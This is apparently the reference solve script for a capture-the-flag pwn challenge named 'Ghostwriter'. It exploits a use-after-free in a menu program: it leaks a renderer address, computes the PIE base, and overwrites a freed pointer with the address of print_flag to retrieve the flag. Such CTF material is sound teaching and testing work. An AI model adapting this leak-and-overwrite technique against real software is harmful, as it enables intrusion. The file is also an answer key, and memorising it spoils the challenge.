#!/usr/bin/env python3
import argparse
import re
import os
import select
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path

PROMPT = b"> "

class Tube:
    def __init__(self, proc=None, sock=None):
        self.proc = proc
        self.sock = sock
        self.buf = bytearray()

    def _recv(self, n=4096):
        if self.sock is not None:
            return self.sock.recv(n)
        return os.read(self.proc.stdout.fileno(), n)

    def send(self, data):
        if isinstance(data, str):
            data = data.encode()
        if self.sock is not None:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def recv_until(self, marker, timeout=3.0):
        deadline = time.time() + timeout
        while marker not in self.buf:
            if time.time() > deadline:
                raise TimeoutError(f"timed out waiting for {marker!r}; got {bytes(self.buf)!r}")
            chunk = self._recv(4096)
            if not chunk:
                raise EOFError(bytes(self.buf))
            if isinstance(chunk, str):
                chunk = chunk.encode()
            self.buf.extend(chunk)
        idx = self.buf.index(marker) + len(marker)
        out = bytes(self.buf[:idx])
        del self.buf[:idx]
        return out

    def recv_some(self, timeout=1.0):
        end = time.time() + timeout
        out = bytearray(self.buf)
        self.buf.clear()
        while time.time() < end:
            remaining = max(0.01, end - time.time())
            try:
                if self.sock is not None:
                    self.sock.settimeout(remaining)
                    chunk = self.sock.recv(4096)
                else:
                    ready, _, _ = select.select([self.proc.stdout], [], [], remaining)
                    if not ready:
                        break
                    chunk = os.read(self.proc.stdout.fileno(), 4096)
            except (socket.timeout, TimeoutError):
                break
            if not chunk:
                break
            if isinstance(chunk, str):
                chunk = chunk.encode()
            out.extend(chunk)
            if b"GCTF26{" in out:
                break
        return bytes(out)


def symbols(binary):
    out = subprocess.check_output(["nm", "-an", str(binary)], text=True)
    wanted = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[2] in {"render_document", "print_flag"}:
            wanted[parts[2]] = int(parts[0], 16)
    missing = {"render_document", "print_flag"} - wanted.keys()
    if missing:
        raise RuntimeError(f"missing symbols: {sorted(missing)}")
    return wanted


def menu_choice(tube, choice):
    tube.recv_until(PROMPT)
    tube.send(f"{choice}\n")


def exploit(tube, binary):
    sym = symbols(binary)

    menu_choice(tube, 1)
    tube.recv_until(b"Created draft 0.\n")

    menu_choice(tube, 3)
    tube.recv_until(b"Draft id: ")
    tube.send("0\n")
    tube.recv_until(b"editor still remembers")

    menu_choice(tube, 4)
    tube.recv_until(b"Text length (0-47): ")
    tube.send("8\n")
    tube.recv_until(b"Text: ")
    tube.send(b"haunted!\n")
    tube.recv_until(b"Queued print job 0.\n")

    menu_choice(tube, 5)
    tube.recv_until(b"Job id: ")
    tube.send("0\n")
    leak_output = tube.recv_until(PROMPT)
    match = re.search(rb"Renderer debug address: (0x[0-9a-fA-F]+)", leak_output)
    if not match:
        raise RuntimeError(f"failed to find leak in: {leak_output!r}")
    leaked_render = int(match.group(1), 16)

    pie_base = leaked_render - sym["render_document"]
    print_flag = pie_base + sym["print_flag"]
    print(f"[+] render_document leak: {leaked_render:#x}")
    print(f"[+] PIE base:             {pie_base:#x}")
    print(f"[+] print_flag:           {print_flag:#x}")

    tube.send("2\n")
    tube.recv_until(b"Draft id: ")
    tube.send("0\n")
    tube.recv_until(b"Bytes to write (0-64): ")
    payload = b"A" * 48 + struct.pack("<Q", print_flag)
    tube.send(f"{len(payload)}\n".encode())
    tube.recv_until(b"Data: ")
    tube.send(payload + b"\n")
    tube.recv_until(b"Draft updated.\n")

    menu_choice(tube, 6)
    tube.recv_until(b"Job id: ")
    tube.send("0\n")
    out = tube.recv_some()
    print(out.decode(errors="replace"), end="")
    if b"GCTF26{" not in out:
        raise RuntimeError("exploit completed but no flag was printed")


def main():
    parser = argparse.ArgumentParser(description="Reference solve for Ghostwriter")
    parser.add_argument(
        "--binary",
        default=str(Path(__file__).resolve().parents[1] / "dist" / "chall"),
    )
    parser.add_argument(
        "--flag-path",
        default=str(Path(__file__).resolve().parents[1] / "src" / "flag.txt"),
        help="local flag path to pass through FLAG_PATH",
    )
    parser.add_argument("--host")
    parser.add_argument("--port", type=int, default=31337)
    args = parser.parse_args()

    binary = Path(args.binary).resolve()
    if args.host:
        sock = socket.create_connection((args.host, args.port), timeout=3.0)
        tube = Tube(sock=sock)
    else:
        env = os.environ.copy()
        if args.flag_path:
            env["FLAG_PATH"] = str(Path(args.flag_path).resolve())
        proc = subprocess.Popen(
            [str(binary)],
            cwd=str(binary.parent.parent),
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            env=env,
        )
        tube = Tube(proc=proc)
    exploit(tube, binary)

if __name__ == "__main__":
    main()
